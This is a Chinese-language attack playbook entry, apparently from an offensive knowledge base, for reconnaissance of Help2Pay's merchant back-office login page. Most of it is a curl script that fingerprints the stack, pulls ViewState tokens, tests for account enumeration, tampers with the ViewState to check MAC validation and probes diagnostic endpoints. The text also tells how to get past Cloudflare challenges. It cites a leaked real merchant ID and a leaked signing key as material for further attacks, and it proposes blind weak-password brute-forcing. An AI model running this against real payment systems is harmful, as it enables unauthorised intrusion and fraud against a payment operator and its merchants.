## Help2Pay 商户后台 Login.aspx 暴露 + 指纹/配置泄露（可利用面有限的负性收口）

### 前置条件
- 目标为第三方支付商（本例 Help2Pay / 头标识 H2P v2.0.1）的**商户管理后台**，常挂在 merchant.<支付商域> 之类子域。
- 出网可达该子域；Cloudflare 前置时本机直连用 `--noproxy '*'`，否则按环境走代理。
- 同域常并存 api. / api2. / admin. 子域（wildcard DNS），同属该运营商网关栈，可一并纳入测绘。

### 请求/命令
```bash
H=https://merchant.<支付商域>/Login.aspx
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36'

# 1) 指纹：头 + 页面
curl -sS --noproxy '*' -A "$UA" -D - -o login.html "$H"
grep -oiE 'x-aspnet-version|server:|x-powered-by' <(curl -sSI --noproxy '*' -A "$UA" "$H")
grep -oE 'Styles/h2p/[^"]+\.css\?v=[0-9.]+' login.html   # 例：?v=2.0.1 → H2P v2.0.1

# 2) 取 ViewState/EventValidation（后续构造登录 POST 用）
grep -oE 'name="(__VIEWSTATE|__EVENTVALIDATION|__VIEWSTATEGENERATOR)"[^>]*value="[^"]*"' login.html

# 3) 不可枚举对照：两个完全不同的商户号/用户名，比对失败文案是否逐字相同
post_login(){ # $1=MerchantCode $2=UserName
  curl -sS --noproxy '*' -A "$UA" -X POST "$H" \
    --data-urlencode "__VIEWSTATE=$VS" --data-urlencode "__EVENTVALIDATION=$EV" \
    --data-urlencode "ctl00\$ContentPlaceHolder1\$logMerchant\$MerchantCode=$1" \
    --data-urlencode "ctl00\$ContentPlaceHolder1\$logMerchant\$UserName=$2" \
    --data-urlencode "ctl00\$ContentPlaceHolder1\$logMerchant\$Password=zzzzzz" \
    --data-urlencode "ctl00\$ContentPlaceHolder1\$logMerchant\$LoginButton=Login" \
    | grep -oiE 'login attempt was not successful[^<]*'
}
post_login INT1353 admin   # 真实商户号 + 常见用户名
post_login NOPE999 nouser  # 伪造商户号 + 伪造用户
# 文案逐字相同 ⇒ 不可枚举（用户名/商户号存在性均无 oracle）

# 4) ViewState MAC 强制校验判定：截断末 8 字符再 POST
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}\n' -X POST "$H" \
  --data-urlencode "__VIEWSTATE=${VS%????????}" \
  --data-urlencode "__EVENTVALIDATION=$EV" \
  --data-urlencode "ctl00\$ContentPlaceHolder1\$logMerchant\$LoginButton=Login"
# 期望 500（Runtime Error）；customErrors=On 时不吐堆栈

# 5) 配置/诊断端点是否越墙
for p in trace.axd elmah.axd elmah; do
  echo -n "$p => "; curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{redirect_url}\n' "https://merchant.<支付商域>/$p"
done
# 期望 302 → /Login.aspx 之类（被登录墙拦截）
```

### 判据
- `x-aspnet-version: 4.0.30319` + `x-powered-by: ASP.NET` + `Styles/h2p/*.css?v=<ver>` ⇒ ASP.NET 4.0 WebForms + H2P 版本，据此可判同栈站群（api/api2/admin 子域）。
- 两套不同商户号/用户名失败文案逐字相同 ⇒ **不可枚举**，弱凭据爆破只能盲跑（注意锁定/频控）。
- 截断 `__VIEWSTATE` 返回 **500 Runtime Error** ⇒ ViewState MAC（含 `__VIEWSTATEGENERATOR`）强制校验开 ⇒ 经典 ViewState 反序列化 command execution validation **不可用**；`customErrors=On` 使堆栈不外泄。
- `trace.axd` / `elmah(.axd)` 被 302 到登录页 ⇒ 诊断页也需鉴权，无额外信息。
- 四条全阴 ⇒ 定性为「可利用面有限的公网管理入口」，价值仅为**后台线路定位 + 后续弱凭据验证/供应链分析**的前置测绘，不要在经典 ASP.NET 打法上反复消耗。

### 失败时的常见原因（误判纠正）
- 把 200 登录页当成「弱口令没试成功」——先做不可枚举对照，文案一致就别指望用户名枚举。
- 试图跑 ViewState 反序列化 gadget——本栈 MAC 强制，500 是 MAC 校验失败而非利用失败，直接放弃该路线。
- `trace.axd` 200 但内容是登录页——看 redirect_url/最终 URL，多半是 302 后跟随；用 `-o /dev/null -w '%{http_code} %{redirect_url}'` 而不是盲目跟 -L。
- Cloudflare 前置下 403/挑战——带完整浏览器 UA/Cookie、必要时换出口；`--noproxy '*'` 与走代理按环境选对，别把 fake-ip 超时误当目标不可达。

### 后续方向
- 同站群其它后台（会员站后台、运营后台）的弱凭据/会话签发缺陷（参见同任务其它条目）。
- 对 api/api2/admin 子域做接口层测绘（走查支付回调/对账/退款类接口的鉴权口径）。
- 泄露的商户号（如 INT1353）+ 收银台签名 Key（见「隐藏在线支付通道枚举」条目）配合做网关验签结构分析。